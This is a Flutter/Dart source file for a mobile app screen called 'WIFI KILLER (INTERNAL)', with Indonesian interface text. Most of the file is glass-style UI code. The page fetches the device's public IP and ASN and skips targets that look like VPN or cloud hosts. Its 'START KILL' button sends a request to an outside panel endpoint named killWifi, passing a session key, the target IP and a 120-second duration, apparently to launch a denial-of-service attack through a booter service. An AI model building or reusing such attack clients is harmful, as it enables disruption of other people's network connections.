import 'dart:convert';
import 'dart:ui';
import 'package:flutter/material.dart';
import 'package:http/http.dart' as http;

// ═══════════════════════════════════════════════════════════════
//  LIQUID GLASS PALETTE — Monochrome
// ═══════════════════════════════════════════════════════════════
class LG {
  static const bgMain       = Color(0xFF0A0A0C);
  static const bgSurface    = Color(0xFF14161A);

  static const glassLight   = Color(0x14FFFFFF);
  static const glassDark    = Color(0x0AFFFFFF);
  static const borderSoft   = Color(0x1AFFFFFF);
  static const borderMid    = Color(0x26FFFFFF);
  static const borderHard   = Color(0x33FFFFFF);

  static const textPrimary   = Color(0xFFF5F5F7);
  static const textSecondary = Color(0xFF9A9AA0);
  static const textDim       = Color(0xFF5A5A62);

  static const accentWhite   = Color(0xFFFFFFFF);
  static const accentRed     = Color(0xFFFF8A8A);
  static const accentGreen   = Color(0xFF86EFAC);
  static const accentBlue    = Color(0xFF8AB4FF);
  static const accentOrange  = Color(0xFFFFB86B);
}

class WifiInternalPage extends StatefulWidget {
  final String sessionKey;
  const WifiInternalPage({super.key, required this.sessionKey});

  @override
  State<WifiInternalPage> createState() => _WifiInternalPageState();
}

class _WifiInternalPageState extends State<WifiInternalPage> {
  String publicIp = "-";
  String region = "-";
  String asn = "-";
  bool isVpn = false;
  bool isLoading = true;
  bool isAttacking = false;

  @override
  void initState() {
    super.initState();
    _loadPublicInfo();
  }

  Future<void> _loadPublicInfo() async {
    setState(() => isLoading = true);

    try {
      final ipRes =
          await http.get(Uri.parse("https://api.ipify.org?format=json"));
      final ipJson = jsonDecode(ipRes.body);
      final ip = ipJson['ip'];

      final infoRes = await http.get(Uri.parse(
          "http://ip-api.com/json/$ip?fields=as,regionName,status,query"));
      final info = jsonDecode(infoRes.body);

      final asnRaw = (info['as'] as String).toLowerCase();
      final isBlockedAsn = asnRaw.contains("vpn") ||
          asnRaw.contains("cloud") ||
          asnRaw.contains("digitalocean") ||
          asnRaw.contains("aws") ||
          asnRaw.contains("google");

      if (mounted) {
        setState(() {
          publicIp = ip;
          region = info['regionName'] ?? "-";
          asn = info['as'] ?? "-";
          isVpn = isBlockedAsn;
          isLoading = false;
        });
      }
    } catch (e) {
      if (mounted) {
        setState(() {
          publicIp = region = asn = "Error";
          isLoading = false;
        });
      }
    }
  }

  Future<void> _attackTarget() async {
    setState(() => isAttacking = true);
    final url = Uri.parse(
        "http://panel.pterodactyl.cloud:4569/killWifi?key=${widget.sessionKey}&target=$publicIp&duration=120");
    try {
      final res = await http.get(url);
      if (res.statusCode == 200) {
        _showAlert("✅ Attack Sent", "WiFi attack sent to $publicIp",
            isSuccess: true);
      } else {
        _showAlert("❌ Failed", "Server rejected request.",
            isSuccess: false);
      }
    } catch (e) {
      _showAlert("Error", "Network error: $e", isSuccess: false);
    } finally {
      if (mounted) setState(() => isAttacking = false);
    }
  }

  // ═══════════════════════════════════════════════════════════
  //  POPUP — LIQUID GLASS
  // ═══════════════════════════════════════════════════════════
  void _showAlert(String title, String message, {bool isSuccess = false}) {
    if (!mounted) return;

    final accentColor = isSuccess ? LG.accentGreen : LG.accentRed;
    final iconData =
        isSuccess ? Icons.check_circle_outline : Icons.error_outline;

    showGeneralDialog(
      context: context,
      barrierDismissible: true,
      barrierLabel: '',
      barrierColor: Colors.black.withValues(alpha: 0.7),
      transitionDuration: const Duration(milliseconds: 300),
      transitionBuilder: (_, anim, __, child) => ScaleTransition(
        scale: CurvedAnimation(parent: anim, curve: Curves.easeOutBack),
        child: FadeTransition(opacity: anim, child: child),
      ),
      pageBuilder: (ctx, _, __) => Dialog(
        backgroundColor: Colors.transparent,
        insetPadding: const EdgeInsets.symmetric(horizontal: 24),
        child: ClipRRect(
          borderRadius: BorderRadius.circular(24),
          child: BackdropFilter(
            filter: ImageFilter.blur(sigmaX: 40, sigmaY: 40),
            child: Container(
              padding: const EdgeInsets.all(24),
              decoration: BoxDecoration(
                gradient: LinearGradient(
                  begin: Alignment.topLeft,
                  end: Alignment.bottomRight,
                  colors: [
                    Colors.white.withValues(alpha: 0.12),
                    Colors.white.withValues(alpha: 0.04),
                  ],
                ),
                borderRadius: BorderRadius.circular(24),
                border: Border.all(
                  color: Colors.white.withValues(alpha: 0.18),
                  width: 1.2,
                ),
                boxShadow: [
                  BoxShadow(
                    color: Colors.black.withValues(alpha: 0.6),
                    blurRadius: 40,
                    offset: const Offset(0, 15),
                  ),
                ],
              ),
              child: Column(
                mainAxisSize: MainAxisSize.min,
                children: [
                  Container(
                    width: 68,
                    height: 68,
                    decoration: BoxDecoration(
                      shape: BoxShape.circle,
                      gradient: LinearGradient(
                        begin: Alignment.topLeft,
                        end: Alignment.bottomRight,
                        colors: [
                          Colors.white.withValues(alpha: 0.15),
                          Colors.white.withValues(alpha: 0.05),
                        ],
                      ),
                      border: Border.all(
                        color: Colors.white.withValues(alpha: 0.20),
                        width: 1.2,
                      ),
                      boxShadow: [
                        BoxShadow(
                          color: accentColor.withValues(alpha: 0.20),
                          blurRadius: 25,
                        ),
                      ],
                    ),
                    child: Center(
                      child: Icon(iconData, color: accentColor, size: 30),
                    ),
                  ),
                  const SizedBox(height: 16),
                  Text(
                    title,
                    textAlign: TextAlign.center,
                    style: const TextStyle(
                      color: LG.textPrimary,
                      fontSize: 17,
                      fontWeight: FontWeight.w800,
                      letterSpacing: 0.5,
                    ),
                  ),
                  const SizedBox(height: 10),
                  Text(
                    message,
                    textAlign: TextAlign.center,
                    style: const TextStyle(
                      color: LG.textSecondary,
                      fontSize: 13,
                      height: 1.5,
                      fontWeight: FontWeight.w500,
                    ),
                  ),
                  const SizedBox(height: 22),
                  SizedBox(
                    width: double.infinity,
                    height: 48,
                    child: ClipRRect(
                      borderRadius: BorderRadius.circular(14),
                      child: BackdropFilter(
                        filter: ImageFilter.blur(sigmaX: 10, sigmaY: 10),
                        child: ElevatedButton(
                          onPressed: () => Navigator.pop(ctx),
                          style: ElevatedButton.styleFrom(
                            backgroundColor:
                                Colors.white.withValues(alpha: 0.12),
                            foregroundColor: LG.textPrimary,
                            shape: RoundedRectangleBorder(
                              borderRadius: BorderRadius.circular(14),
                              side: BorderSide(
                                color: Colors.white.withValues(alpha: 0.25),
                                width: 1.2,
                              ),
                            ),
                            elevation: 0,
                          ),
                          child: const Text(
                            "OK",
                            style: TextStyle(
                              color: LG.textPrimary,
                              fontWeight: FontWeight.w800,
                              letterSpacing: 2,
                              fontSize: 13,
                            ),
                          ),
                        ),
                      ),
                    ),
                  ),
                ],
              ),
            ),
          ),
        ),
      ),
    );
  }

  // ═══════════════════════════════════════════════════════════
  //  INFO CARD — GLASS
  // ═══════════════════════════════════════════════════════════
  Widget _infoCard(String title, String value, IconData icon) {
    return Container(
      margin: const EdgeInsets.only(bottom: 12),
      child: ClipRRect(
        borderRadius: BorderRadius.circular(16),
        child: BackdropFilter(
          filter: ImageFilter.blur(sigmaX: 15, sigmaY: 15),
          child: Container(
            padding:
                const EdgeInsets.symmetric(horizontal: 16, vertical: 14),
            decoration: BoxDecoration(
              gradient: LinearGradient(
                begin: Alignment.topLeft,
                end: Alignment.bottomRight,
                colors: [
                  Colors.white.withValues(alpha: 0.08),
                  Colors.white.withValues(alpha: 0.03),
                ],
              ),
              borderRadius: BorderRadius.circular(16),
              border: Border.all(
                color: Colors.white.withValues(alpha: 0.12),
                width: 1,
              ),
            ),
            child: Row(
              children: [
                Container(
                  width: 42,
                  height: 42,
                  decoration: BoxDecoration(
                    shape: BoxShape.circle,
                    color: Colors.white.withValues(alpha: 0.08),
                    border: Border.all(
                      color: Colors.white.withValues(alpha: 0.15),
                      width: 1,
                    ),
                  ),
                  child: Icon(icon, color: LG.textPrimary, size: 20),
                ),
                const SizedBox(width: 14),
                Expanded(
                  child: Column(
                    crossAxisAlignment: CrossAxisAlignment.start,
                    children: [
                      Text(
                        title,
                        style: const TextStyle(
                          color: LG.textSecondary,
                          fontSize: 11,
                          fontWeight: FontWeight.w800,
                          letterSpacing: 1,
                        ),
                      ),
                      const SizedBox(height: 4),
                      Text(
                        value,
                        style: const TextStyle(
                          color: LG.textPrimary,
                          fontSize: 14,
                          fontWeight: FontWeight.w700,
                        ),
                      ),
                    ],
                  ),
                ),
              ],
            ),
          ),
        ),
      ),
    );
  }

  // ═══════════════════════════════════════════════════════════
  //  BUILD
  // ═══════════════════════════════════════════════════════════
  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: LG.bgMain,
      extendBodyBehindAppBar: true,
      appBar: _buildAppBar(),
      body: Stack(
        children: [
          // Ambient blobs
          Positioned(
            top: -100,
            right: -80,
            child: Container(
              width: 300,
              height: 300,
              decoration: BoxDecoration(
                shape: BoxShape.circle,
                gradient: RadialGradient(
                  colors: [
                    Colors.white.withValues(alpha: 0.05),
                    Colors.transparent,
                  ],
                ),
              ),
            ),
          ),
          Positioned(
            bottom: -100,
            left: -100,
            child: Container(
              width: 320,
              height: 320,
              decoration: BoxDecoration(
                shape: BoxShape.circle,
                gradient: RadialGradient(
                  colors: [
                    Colors.white.withValues(alpha: 0.03),
                    Colors.transparent,
                  ],
                ),
              ),
            ),
          ),

          SafeArea(
            child: Padding(
              padding: const EdgeInsets.all(16),
              child: isLoading
                  ? const Center(
                      child: CircularProgressIndicator(
                        color: LG.textPrimary,
                        strokeWidth: 2.5,
                      ),
                    )
                  : SingleChildScrollView(
                      child: Column(
                        crossAxisAlignment: CrossAxisAlignment.stretch,
                        children: [
                          // ─── HEADER ───
                          Row(
                            children: [
                              Container(
                                width: 3,
                                height: 26,
                                decoration: BoxDecoration(
                                  color: LG.textPrimary,
                                  borderRadius: BorderRadius.circular(2),
                                ),
                              ),
                              const SizedBox(width: 12),
                              const Text(
                                "SYSTEM INFORMATION",
                                style: TextStyle(
                                  color: LG.textPrimary,
                                  fontSize: 15,
                                  fontWeight: FontWeight.w900,
                                  letterSpacing: 1.5,
                                ),
                              ),
                            ],
                          ),
                          const SizedBox(height: 16),

                          // ─── INFO CARDS ───
                          _infoCard("IP Address", publicIp,
                              Icons.language_rounded),
                          _infoCard("Region", region, Icons.map_rounded),
                          _infoCard("ASN", asn, Icons.storage_rounded),

                          const SizedBox(height: 20),

                          // ─── VPN WARNING ───
                          if (isVpn) _buildVpnWarning(),

                          // ─── ATTACK BUTTON ───
                          if (!isVpn) _buildAttackButton(),

                          const SizedBox(height: 30),
                        ],
                      ),
                    ),
            ),
          ),
        ],
      ),
    );
  }

  // ═══════════════════════════════════════════════════════════
  //  VPN WARNING — GLASS + AKSEN ORANGE SUBTLE
  // ═══════════════════════════════════════════════════════════
  Widget _buildVpnWarning() {
    return ClipRRect(
      borderRadius: BorderRadius.circular(16),
      child: BackdropFilter(
        filter: ImageFilter.blur(sigmaX: 20, sigmaY: 20),
        child: Container(
          padding: const EdgeInsets.all(16),
          decoration: BoxDecoration(
            gradient: LinearGradient(
              begin: Alignment.topLeft,
              end: Alignment.bottomRight,
              colors: [
                LG.accentOrange.withValues(alpha: 0.10),
                Colors.white.withValues(alpha: 0.03),
              ],
            ),
            borderRadius: BorderRadius.circular(16),
            border: Border.all(
              color: LG.accentOrange.withValues(alpha: 0.30),
              width: 1.2,
            ),
          ),
          child: Row(
            children: [
              Container(
                width: 44,
                height: 44,
                decoration: BoxDecoration(
                  shape: BoxShape.circle,
                  color: Colors.white.withValues(alpha: 0.08),
                  border: Border.all(
                    color: LG.accentOrange.withValues(alpha: 0.40),
                    width: 1.2,
                  ),
                ),
                child: Icon(Icons.warning_amber_rounded,
                    color: LG.accentOrange, size: 22),
              ),
              const SizedBox(width: 14),
              const Expanded(
                child: Column(
                  crossAxisAlignment: CrossAxisAlignment.start,
                  children: [
                    Text(
                      "TARGET TERDETEKSI VPN",
                      style: TextStyle(
                        color: LG.textPrimary,
                        fontSize: 12,
                        fontWeight: FontWeight.w800,
                        letterSpacing: 0.5,
                      ),
                    ),
                    SizedBox(height: 4),
                    Text(
                      "Target berasal dari VPN/Hosting.\nSerangan dibatalkan.",
                      style: TextStyle(
                        color: LG.textSecondary,
                        fontSize: 11,
                        fontWeight: FontWeight.w500,
                        height: 1.4,
                      ),
                    ),
                  ],
                ),
              ),
            ],
          ),
        ),
      ),
    );
  }

  // ═══════════════════════════════════════════════════════════
  //  ATTACK BUTTON — GLASS + AKSEN MERAH
  // ═══════════════════════════════════════════════════════════
  Widget _buildAttackButton() {
    return Center(
      child: GestureDetector(
        onTap: isAttacking ? null : _attackTarget,
        child: AnimatedContainer(
          duration: const Duration(milliseconds: 150),
          padding:
              const EdgeInsets.symmetric(horizontal: 40, vertical: 16),
          decoration: BoxDecoration(
            color: Colors.white.withValues(
                alpha: isAttacking ? 0.05 : 0.10),
            borderRadius: BorderRadius.circular(30),
            border: Border.all(
              color: isAttacking
                  ? Colors.white.withValues(alpha: 0.08)
                  : LG.accentRed.withValues(alpha: 0.40),
              width: 1.2,
            ),
            boxShadow: isAttacking
                ? []
                : [
                    BoxShadow(
                      color: LG.accentRed.withValues(alpha: 0.15),
                      blurRadius: 20,
                    ),
                  ],
          ),
          child: Row(
            mainAxisSize: MainAxisSize.min,
            children: [
              Icon(
                isAttacking
                    ? Icons.hourglass_top_rounded
                    : Icons.wifi_off_rounded,
                color: isAttacking ? LG.textDim : LG.accentRed,
                size: 20,
              ),
              const SizedBox(width: 10),
              Text(
                isAttacking ? "ATTACKING..." : "START KILL",
                style: TextStyle(
                  color:
                      isAttacking ? LG.textDim : LG.textPrimary,
                  fontWeight: FontWeight.w900,
                  fontSize: 13,
                  letterSpacing: 2,
                ),
              ),
            ],
          ),
        ),
      ),
    );
  }

  // ═══════════════════════════════════════════════════════════
  //  APP BAR
  // ═══════════════════════════════════════════════════════════
  PreferredSizeWidget _buildAppBar() {
    return AppBar(
      backgroundColor: Colors.transparent,
      elevation: 0,
      leading: Padding(
        padding: const EdgeInsets.only(left: 12),
        child: GestureDetector(
          onTap: () => Navigator.pop(context),
          child: Container(
            width: 40,
            height: 40,
            decoration: BoxDecoration(
              color: Colors.white.withValues(alpha: 0.08),
              borderRadius: BorderRadius.circular(12),
              border: Border.all(
                color: Colors.white.withValues(alpha: 0.15),
                width: 1,
              ),
            ),
            child: const Icon(
              Icons.arrow_back_ios_new_rounded,
              color: LG.textPrimary,
              size: 16,
            ),
          ),
        ),
      ),
      leadingWidth: 60,
      centerTitle: true,
      title: const Text(
        "WIFI KILLER (INTERNAL)",
        style: TextStyle(
          color: LG.textPrimary,
          fontWeight: FontWeight.w800,
          fontSize: 15,
          letterSpacing: 1.5,
        ),
      ),
    );
  }
}